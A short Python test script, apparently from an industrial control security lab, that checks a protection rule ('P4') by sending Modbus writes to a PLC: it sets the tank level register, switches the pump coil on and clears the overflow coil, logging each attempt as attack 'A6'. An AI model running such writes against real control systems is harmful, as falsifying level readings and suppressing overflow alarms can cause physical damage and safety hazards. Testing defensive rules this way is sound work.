#!/usr/bin/env python3
"""A6 - test della regola P4: scrittura diretta degli output di stato (level, pump, overflow)."""
import csv, sys, time
from datetime import datetime, timezone
from pymodbus.client import ModbusTcpClient

PLC = "10.10.10.130"
LOG = "attacchi_log.csv"

def adesso():
    return datetime.now(timezone.utc).isoformat(timespec="microseconds")

def registra(attacco, descrizione, risposta):
    esito = "errore" if risposta.isError() else "ok"
    riga = [adesso(), attacco, descrizione, esito]
    with open(LOG, "a", newline="") as f:
        csv.writer(f).writerow(riga)
    print(*riga)

c = ModbusTcpClient(PLC, port=502, timeout=2)
c.connect()
# P4: reg 0 (level), coil 0 (pump), coil 4 (overflow) mai scrivibili da rete
registra("A6", "FC6 registro 0 (level) = 300", c.write_register(0, 300))
time.sleep(12)   # oltre la finestra di 10 s di P7, per isolare P4
registra("A6", "FC5 coil 0 (pump) = 1", c.write_coil(0, True))
time.sleep(12)
registra("A6", "FC5 coil 4 (overflow) = 0", c.write_coil(4, False))
c.close()
